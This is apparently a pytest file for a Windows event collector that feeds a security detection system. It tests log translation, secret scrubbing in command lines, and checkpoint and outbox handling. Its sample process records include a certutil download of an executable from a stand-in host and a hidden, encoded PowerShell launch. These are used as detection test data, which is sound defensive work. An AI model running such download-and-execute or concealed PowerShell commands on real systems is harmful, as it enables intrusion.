"""Operational edition, day 4: the Windows collector's translation of event records, its scrubbing of command lines,
and its loop (checkpoint, outbox, Sysmon preference), with a stand-in for the Windows log reader."""
import json
from datetime import datetime, timezone

from ops_helpers import add_source, fresh, login

from collector.agent import Collector
from collector.mapping import SECURITY, SYSMON, parse_xml, scrub_command_line, to_event
from lateral_ops import rules as R
from lateral_ops.sender import Emitter
from lateral_ops.worker import run_once

NS = "http://schemas.microsoft.com/win/2004/08/events/event"


def xml(eid, record, data, channel=SECURITY, t="2026-12-07T12:34:56.1234567Z", computer="LAPTOP-1OH9NNKL"):
    fields = "".join(f'<Data Name="{k}">{v}</Data>' for k, v in data.items())
    return (f'<Event xmlns="{NS}"><System><Provider Name="x"/><EventID>{eid}</EventID><TimeCreated SystemTime="{t}"/>'
            f"<EventRecordID>{record}</EventRecordID><Channel>{channel}</Channel><Computer>{computer}</Computer></System>"
            f"<EventData>{fields}</EventData></Event>")


def logon(record, user="pavan", ltype=2, ip="-", **extra):
    return xml(4624, record, {"TargetUserName": user, "TargetDomainName": "LAPTOP-1OH9NNKL", "LogonType": ltype, "IpAddress": ip,
                              "TargetLogonId": "0x5a1f2", "AuthenticationPackageName": "Negotiate", "ElevatedToken": "%%1843", **extra})


def failed(record, user="pavan", sub="0xC000006A", ip="192.168.43.20"):
    return xml(4625, record, {"TargetUserName": user, "TargetDomainName": "LAPTOP-1OH9NNKL", "Status": "0xC000006D", "SubStatus": sub,
                              "LogonType": 3, "IpAddress": ip, "WorkstationName": "PHONE"})


def test_logons_are_translated_and_noise_is_left_out():
    ev = to_event(parse_xml(logon(10, ip="192.168.43.7")))
    assert ev["event_type"] == "windows.logon.success" and ev["account"] == "pavan" and ev["src_ip"] == "192.168.43.7"
    assert ev["ts"] == "2026-12-07T12:34:56.123456+00:00" and ev["source_event_id"] == "sec-10-20261207123456123456" and ev["host"] == "LAPTOP-1OH9NNKL"
    assert ev["details"]["logon_kind"] == "interactive" and ev["src_ip"] is not None
    assert to_event(parse_xml(logon(11, ip="-")))["src_ip"] is None
    assert to_event(parse_xml(logon(12, user="LAPTOP-1OH9NNKL$"))) is None              # the computer's own account
    assert to_event(parse_xml(logon(13, user="SYSTEM"))) is None
    assert to_event(parse_xml(logon(14, user="DWM-1"))) is None
    assert to_event(parse_xml(logon(15, ltype=5))) is None                              # service logon
    f = to_event(parse_xml(failed(16)))
    assert f["event_type"] == "windows.logon.failure" and f["details"]["reason"] == "wrong password" and f["src_ip"] == "192.168.43.20"
    assert to_event(parse_xml(failed(17, sub="0xC0000064")))["details"]["reason"] == "no such user"


def test_process_network_and_dns_records():
    p = to_event(parse_xml(xml(4688, 20, {"SubjectUserName": "pavan", "NewProcessName": r"C:\Windows\System32\certutil.exe",
                                          "ParentProcessName": r"C:\Windows\System32\cmd.exe", "TokenElevationType": "%%1938",
                                          "CommandLine": "certutil -urlcache -f http://x/y.exe y.exe"})))
    assert p["event_type"] == "process.start" and p["process"].endswith("certutil.exe") and p["details"]["elevation"] == "limited"
    assert to_event(parse_xml(xml(4688, 21, {"SubjectUserName": "LAPTOP-1OH9NNKL$", "NewProcessName": "x.exe"}))) is None
    s1 = to_event(parse_xml(xml(1, 30, {"User": "LAPTOP-1OH9NNKL\\pavan", "Image": r"C:\x\powershell.exe", "ParentImage": "explorer.exe",
                                        "CommandLine": "powershell -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA",
                                        "IntegrityLevel": "Medium"}, channel=SYSMON)))
    assert s1["account"] == "pavan" and s1["source_event_id"].startswith("sysmon-30-")
    assert "-enc [encoded, 32 characters]" in s1["details"]["command_line"] and "SQBFAFgA" not in s1["details"]["command_line"]
    s3 = to_event(parse_xml(xml(3, 31, {"User": "LAPTOP\\pavan", "Image": "chrome.exe", "Protocol": "tcp", "Initiated": "true",
                                        "SourceIp": "192.168.43.5", "DestinationIp": "142.250.1.1", "DestinationPort": "443",
                                        "DestinationHostname": "-"}, channel=SYSMON)))
    assert s3["event_type"] == "network.connection" and s3["dest"] == "142.250.1.1:443" and s3["details"]["outgoing"] is True
    s22 = to_event(parse_xml(xml(22, 32, {"User": "LAPTOP\\pavan", "Image": "chrome.exe", "QueryName": "example.org",
                                          "QueryStatus": "0"}, channel=SYSMON)))
    assert s22["event_type"] == "dns.query" and s22["dest"] == "example.org"
    assert to_event(parse_xml(xml(3, 33, {"User": "NT AUTHORITY\\SYSTEM", "Image": "svchost.exe"}, channel=SYSMON))) is None


def test_command_lines_lose_their_secrets():
    cases = {
        "net use \\\\srv\\share /user:corp\\bob Hunter2!": "Hunter2!",
        "net user bob S3cret-pass /add": "S3cret-pass",
        "app.exe --password=Hunter2 --verbose": "Hunter2",
        "app.exe -Password 'Hunter 2' -Force": "Hunter 2",
        "sqlcmd /pass:Hunter2": "Hunter2",
        "curl https://bob:Hunter2@files.example.org/x": "Hunter2",
        "setx DB_PASSWORD=Hunter2": "Hunter2",
        "powershell $p = ConvertTo-SecureString 'Hunter2' -AsPlainText -Force": "Hunter2",
        "tool.exe token=abcd1234efgh; next": "abcd1234efgh",
    }
    for cmd, secret in cases.items():
        out = scrub_command_line(cmd)
        assert secret not in out, (cmd, out)
    assert scrub_command_line("notepad.exe C:\\notes\\todo.txt") == "notepad.exe C:\\notes\\todo.txt"   # ordinary lines unchanged
    assert scrub_command_line("x" * 900) == "x" * 500 and scrub_command_line(None) is None


class FakeReader:
    """Stands in for collector.winlog: logs with numbered records; Sysmon may be absent."""

    class Unavailable(Exception):
        def __init__(self, state):
            super().__init__(state)
            self.state = state

    def __init__(self, logs, missing=()):
        self.logs, self.missing, self.asked = logs, set(missing), []

    def latest_record(self, channel):
        if channel in self.missing:
            raise self.Unavailable("not installed")
        return max((parse_xml(x)["record"] for x in self.logs.get(channel, [])), default=0)

    def oldest_record(self, channel):
        if channel in self.missing:
            raise self.Unavailable("not installed")
        return min((parse_xml(x)["record"] for x in self.logs.get(channel, [])), default=0)

    def read_after(self, channel, ids, after, limit=500):
        if channel in self.missing:
            raise self.Unavailable("not installed")
        self.asked.append((channel, tuple(ids)))
        return [x for x in self.logs.get(channel, []) if parse_xml(x)["record"] > after and parse_xml(x)["event_id"] in ids][:limit]


def checkpoint(tmp_path, name="cp.json"):
    return json.loads((tmp_path / name).read_text())["channels"]


def stack(tmp_path):
    db, api = fresh()
    R.seed_rules(db)
    db.detection_rules.update_one({"rule_id": "OFF-HOURS"}, {"$set": {"enabled": False}})
    key = add_source(api, login(api, "admin"), "win-laptop", "windows")
    em = Emitter("http://x", key["X-Source-Key"], tmp_path, start=False, name="collector", channels={},
                 send=lambda b: api.post("/api/v1/events/batch", headers=key, json={"events": b}))
    em.http = api                                                                # heartbeats go to the in-process API
    return db, api, em


def test_first_start_reads_from_now_and_later_records_reach_lateral(tmp_path):
    db, api, em = stack(tmp_path)
    old = [logon(i) for i in range(1, 6)]                                       # history from before the collector existed
    reader = FakeReader({SECURITY: list(old)}, missing={SYSMON})
    c = Collector(em, tmp_path / "cp.json", reader)
    assert c.poll_once() == 0 and checkpoint(tmp_path)[SECURITY] == {"record": 5, "oldest": 1}
    assert c.status["Sysmon"] == "not installed" and db.security_events.count_documents({}) == 0
    now = datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.0000000Z")       # recent, so the rules' windows apply
    reader.logs[SECURITY] += [failed(6 + i).replace("2026-12-07T12:34:56.1234567Z", now) for i in range(6)]
    reader.logs[SECURITY].append(logon(12, user="LAPTOP-1OH9NNKL$").replace("2026-12-07T12:34:56.1234567Z", now))
    assert c.poll_once() == 7
    assert checkpoint(tmp_path)[SECURITY]["record"] == 12                          # the skipped record still moves the checkpoint
    assert db.security_events.count_documents({"provenance": "live-windows"}) == 6
    run_once(db, "w", R.load_rules(db))
    a = db.alerts.find_one({"rule_id": "AUTH-FAIL-BURST"})
    assert a and a["account"] == "pavan" and a["provenance"] == "live-windows"
    assert (SECURITY, (4624, 4625, 4688)) in reader.asked                          # no Sysmon: process starts come from 4688
    assert c.status["Process starts"].startswith("none seen yet")


def test_events_wait_in_the_outbox_when_lateral_is_down_and_nothing_is_read_twice(tmp_path):
    db, api, em = stack(tmp_path)
    up = {"now": False}
    real = em.send
    em.send = lambda b: real(b) if up["now"] else (_ for _ in ()).throw(ConnectionError("down"))
    now = datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.0000000Z")       # recent: LATERAL refuses events over 7 days old
    recent = lambda x: x.replace("2026-12-07T12:34:56.1234567Z", now)
    reader = FakeReader({SECURITY: [recent(logon(1))], SYSMON: [recent(xml(1, 1, {"User": "L\\pavan", "Image": "a.exe"}, channel=SYSMON))]})
    c = Collector(em, tmp_path / "cp.json", reader)
    c.poll_once()
    reader.logs[SECURITY].append(recent(logon(2)))
    c.poll_once()
    assert em.status()["pending"] == 1 and checkpoint(tmp_path)[SECURITY]["record"] == 2
    assert (SECURITY, (4624, 4625)) in reader.asked and c.status["Process starts"] == "from Sysmon"
    up["now"] = True
    em.flush()                                                                      # LATERAL is back: the outbox is sent
    assert em.status()["pending"] == 0 and db.security_events.count_documents({}) == 1
    c.close()
    c2 = Collector(em, tmp_path / "cp.json", reader)                               # a restart carries on from the checkpoint
    assert c2.poll_once() == 0 and db.security_events.count_documents({}) == 1
